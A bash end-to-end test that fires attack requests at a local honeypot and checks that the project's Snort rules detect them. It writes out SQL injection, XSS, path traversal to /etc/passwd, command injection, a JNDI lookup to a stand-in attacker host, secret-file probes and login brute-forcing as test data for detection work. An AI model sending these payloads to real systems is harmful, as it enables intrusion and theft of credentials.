#!/usr/bin/env bash
# End-to-end test for the Snort rules.
#
# Starts the honeypot sensor locally, sends one request per attack technique,
# captures the traffic with tcpdump and replays the capture through Snort with
# the project's configuration. Fails if any expected rule did not fire.
#
# Requirements: node >= 22 (with honeypot/node_modules installed), snort 2.9,
# tcpdump, curl. Needs permission to capture on the loopback interface.

set -euo pipefail

ROOT="$(cd "$(dirname "$0")/../.." && pwd)"
PORT=8080
BASE="http://127.0.0.1:${PORT}"
WORK="$(mktemp -d)"
HP_PID=""
TCPDUMP_PID=""

cleanup() {
  [ -n "$TCPDUMP_PID" ] && kill "$TCPDUMP_PID" 2>/dev/null || true
  [ -n "$HP_PID" ] && kill "$HP_PID" 2>/dev/null || true
  rm -rf "$WORK"
}
trap cleanup EXIT

HP_HOST=127.0.0.1 HP_PORT="$PORT" HP_LOG_DIR="$WORK/hp" node "$ROOT/honeypot/src/index.js" >"$WORK/hp.out" 2>&1 &
HP_PID=$!
for _ in $(seq 1 50); do
  curl -fsS "$BASE/api/health" >/dev/null 2>&1 && break
  sleep 0.1
done

tcpdump -i lo -U -s 0 -w "$WORK/capture.pcap" "tcp port ${PORT}" >/dev/null 2>&1 &
TCPDUMP_PID=$!
sleep 1

c() { curl -s -o /dev/null --max-time 3 "$@" || true; }
UA="Mozilla/5.0 (X11; Linux x86_64)"

c -A "$UA" "$BASE/api/cars/models/1%20UNION%20SELECT%20password%20FROM%20users"
c -A "$UA" "$BASE/api/stations?id=1%27%20OR%20%271%27%3D%271"
c -A "$UA" -H 'Content-Type: application/json' -d "{\"username\":\"admin' OR '1'='1\",\"password\":\"x\"}" "$BASE/api/admin/login"
c -A "$UA" "$BASE/?q=%3Cscript%3Ealert(1)%3C/script%3E"
c -A "$UA" -H 'Content-Type: application/json' -d '{"customer_name":"<script>alert(1)</script>"}' "$BASE/api/sessions/start"
c -A "$UA" --path-as-is "$BASE/static/../../etc/passwd"
c -A "$UA" "$BASE/api/stations?host=127.0.0.1%3Bcat%20/etc/hosts"
c -A "$UA" -d 'host=1.1.1.1;id' "$BASE/api/sessions/stop"
c -A "$UA" -H 'X-Api-Version: ${jndi:ldap://attacker.invalid/a}' "$BASE/api/health"
c -A "$UA" "$BASE/.env"
c -A "$UA" "$BASE/.git/config"
c -A "$UA" "$BASE/phpmyadmin/"
c -A "sqlmap/1.8#stable (https://sqlmap.org)" "$BASE/api/stations"
for _ in $(seq 1 12); do
  c -A "$UA" -H 'Content-Type: application/json' -d '{"username":"admin","password":"guess"}' "$BASE/api/admin/login"
done
c -A "$UA" "$BASE/api/admin/export"
c -A "$UA" "$BASE/steve/manager/signin"

# OCPP WebSocket upgrades: with and without the OCPP subprotocol, then a burst.
WS_MODULE="$ROOT/honeypot/node_modules/ws" node - "$PORT" <<'NODE'
const WebSocket = require(process.env.WS_MODULE);
const port = process.argv[2];
const open = (path, protocols) => new Promise((resolve) => {
  const ws = new WebSocket(`ws://127.0.0.1:${port}${path}`, protocols);
  ws.on('open', () => {
    ws.send(JSON.stringify([2, '1', 'BootNotification', { chargePointVendor: 'Test', chargePointModel: 'T1' }]));
    setTimeout(() => { ws.close(); resolve(); }, 50);
  });
  ws.on('error', () => resolve());
  ws.on('unexpected-response', () => resolve());
});
(async () => {
  await open('/ocpp/CP-TEST', ['ocpp1.6']);
  await open('/ocpp/CP-NOPROTO');
  for (let i = 0; i < 22; i += 1) await open(`/ocpp/CP-FLOOD-${i % 5}`, ['ocpp1.6']);
})();
NODE

sleep 1
kill "$TCPDUMP_PID"
wait "$TCPDUMP_PID" 2>/dev/null || true
TCPDUMP_PID=""

snort -q -c "$ROOT/ids/snort.conf" -r "$WORK/capture.pcap" -A fast -l "$WORK" -N -k none -U -y >/dev/null 2>&1
ALERTS="$WORK/alert"
[ -f "$ALERTS" ] || { echo "Snort produced no alert file"; exit 1; }

EXPECTED=(1000001 1000002 1000003 1000004 1000005 1000006 1000007 1000008 1000009 1000010 1000011 1000012 1000013 1000014 1000015 1000016 1000020 1000021 1000022 1000023)
missing=0
for sid in "${EXPECTED[@]}"; do
  if grep -q "\[1:${sid}:" "$ALERTS"; then
    echo "ok      sid ${sid}"
  else
    echo "MISSING sid ${sid}"
    missing=1
  fi
done

if [ -n "${KEEP_DIR:-}" ]; then
  mkdir -p "$KEEP_DIR"
  cp "$ALERTS" "$WORK/capture.pcap" "$WORK/hp/honeypot.jsonl" "$KEEP_DIR/"
fi
echo "$(wc -l <"$ALERTS") alerts in total"
exit "$missing"
